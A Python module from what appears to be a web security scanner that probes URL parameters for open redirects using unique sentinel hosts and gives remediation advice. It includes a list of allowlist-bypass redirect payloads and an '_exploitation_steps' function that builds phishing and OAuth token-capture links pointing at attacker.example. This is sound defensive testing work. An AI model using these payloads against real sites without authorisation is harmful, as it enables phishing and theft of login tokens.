"""
open_redirect — detects open / unvalidated redirects in URL parameters.

For each parameter it injects a unique sentinel external URL and requests WITHOUT following
redirects, then confirms the server sends the user to the attacker-controlled host via the
Location header, a <meta http-equiv=refresh>, or a JavaScript location assignment.

Open redirects are abused in phishing (a link that starts on your trusted domain but lands
on the attacker's) and to bypass redirect allowlists in OAuth/login flows. MEDIUM (HIGH when
the parameter drives an authentication flow). Skipped in safe mode.
"""
from __future__ import annotations

import re
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse

import httpx
from loguru import logger

from scanner.engine import Finding, Severity, ScanEngine
from scanner.vulns._common import Injector, evidence, is_safe_mode, iter_injectors

MODULE = "open_redirect"

_AUTH_HINTS = ("return", "next", "redirect", "redir", "callback", "continue", "back", "go")


def _sentinel_host() -> str:
    return f"hades-{uuid.uuid4().hex[:10]}.example"


def _payloads(host: str) -> list[str]:
    """Redirect payloads that all point at the same unique sentinel host, in bypass variants: a naive
    allowlist may block ``https://evil`` yet still follow a scheme-relative ``//evil`` or a
    backslash/missing-slash form. Confirmation still requires landing on the exact sentinel host."""
    return [
        f"https://{host}/",        # absolute
        f"//{host}/",              # scheme-relative (very common bypass)
        f"https:/{host}/",         # missing-slash
        f"https:{host}",           # scheme + host, no slashes
        f"/\\{host}/",             # backslash trick (browsers treat \ as /)
        f"https://trusted.example@{host}/",   # userinfo confusion (host is after the @)
    ]


def _redirects_to(resp: httpx.Response, sentinel_host: str) -> str | None:
    """Return the mechanism if the response sends the user to sentinel_host, else None."""
    loc = resp.headers.get("location", "")
    if loc and urlparse(loc if "//" in loc else "//" + loc).netloc.endswith(sentinel_host):
        return "Location header"
    body = resp.text[:4000]
    if re.search(rf'http-equiv=["\']?refresh[^>]*{re.escape(sentinel_host)}', body, re.IGNORECASE):
        return "meta refresh"
    if re.search(rf'(location\.(href|replace|assign)\s*[=(]|window\.location)\s*["\'][^"\']*{re.escape(sentinel_host)}',
                 body, re.IGNORECASE):
        return "JavaScript location"
    return None


def _finding(inj: Injector, payload: str, mechanism: str,
             proof_lines: list[str] | None = None) -> Finding:
    proof_url = inj.proof(payload) if inj.proof else None
    auth = any(h in inj.param.lower() for h in _AUTH_HINTS)
    auth_note = (" This parameter name suggests it drives a login/OAuth return flow, so it is rated "
                 "HIGH: beyond phishing, it can defeat the redirect-URI allowlist and leak an OAuth "
                 "code or token to the attacker." if auth
                 else " Rated MEDIUM — primarily a phishing/credibility risk.")
    return Finding(
        module=MODULE,
        title=f"Open Redirect: {inj.param}",
        description=(f"Parameter '{inj.param}' sends the user to an arbitrary external host, confirmed "
                     f"via the {mechanism}: a unique random sentinel host was injected ({payload!r}) and "
                     "the server redirected to it, so this cannot be a mere reflection. Impact: an "
                     "attacker can craft a link that starts on your trusted domain but lands on a "
                     f"malicious site — ideal for phishing and for bypassing redirect allowlists.{auth_note}"),
        severity=Severity.HIGH if auth else Severity.MEDIUM,
        recommendation=("Do not redirect to a user-supplied absolute URL. Prefer server-side mapping of "
                        "an opaque token to a fixed destination. If a target must be accepted, allow only "
                        "a relative path (starts with a single '/', not '//' or '/\\') or an exact-match "
                        "allowlist of hostnames, and reject scheme-relative, backslash and userinfo "
                        "('user@host') forms. For OAuth/SSO, exact-match the registered redirect_uri."),
        raw={"location": inj.label, "parameter": inj.param, "payload": payload,
             "mechanism": mechanism, "proof_url": proof_url, "confidence": "high",
             "verified": True,
             "verification": f"server redirected to the attacker-controlled host via {mechanism}",
             "evidence": proof_lines or [f"injected into {inj.label}: {payload}"],
             "exploitation": _exploitation_steps(inj)},
    )


def _exploitation_steps(inj: Injector) -> list[dict]:
    """Weaponise a confirmed open redirect for phishing / OAuth token theft. Authorised targets only."""
    if inj.proof is None:
        return [{"step": 1, "description": "Set the redirect target to an attacker-controlled URL.",
                 "command": f"<set {inj.param} to https://attacker.example/login>"}]
    return [
        {"step": 1, "description": "Phishing: a link on the trusted domain that lands on the attacker site.",
         "command": inj.proof("https://attacker.example/login")},
        {"step": 2, "description": "Abuse OAuth/SSO redirect allowlists to capture the auth code/token.",
         "command": inj.proof("https://attacker.example/oauth-callback")},
    ]


def _test(engine: ScanEngine, inj: Injector) -> Finding | None:
    # Needs a buildable URL and no auto-redirect — URL parameters only.
    if inj.proof is None:
        return None
    host = _sentinel_host()
    for payload in _payloads(host):
        url = inj.proof(payload)
        try:
            resp = engine.request("GET", url, follow_redirects=False)
        except httpx.HTTPError as exc:
            logger.debug(f"open_redirect: {url} → {exc}")
            continue
        mechanism = _redirects_to(resp, host)
        if mechanism:
            proof_lines = evidence(inj, payload, resp,
                                   indicator=f"redirects to attacker host via {mechanism} → {host}")
            return _finding(inj, payload, mechanism, proof_lines)
    return None


def run(engine: ScanEngine) -> list[Finding]:
    if is_safe_mode(engine):
        return [Finding(MODULE, "Open Redirect Scan Skipped (Safe Mode)",
                        "Active redirect probing was skipped because safe mode is enabled.",
                        Severity.INFO, "Re-run without safe mode on an authorised target.",
                        {"reason": "safe_mode", "confidence": "high"})]

    injectors = [i for i in iter_injectors(engine) if i.proof is not None]
    if not injectors:
        return [Finding(MODULE, "Open Redirect: No Injectable Parameters Found",
                        "No URL parameters were discovered to test.",
                        Severity.INFO, "", {"confidence": "high"})]

    findings: list[Finding] = []
    with ThreadPoolExecutor(max_workers=engine.threads) as pool:
        futures = {pool.submit(_test, engine, inj): inj for inj in injectors}
        for future in as_completed(futures):
            result = future.result()
            if result:
                findings.append(result)

    if not findings:
        return [Finding(MODULE, "Open Redirect: None Detected",
                        f"Tested {len(injectors)} parameter(s); none redirected to an external host.",
                        Severity.INFO, "", {"params_tested": len(injectors), "confidence": "high"})]
    return findings
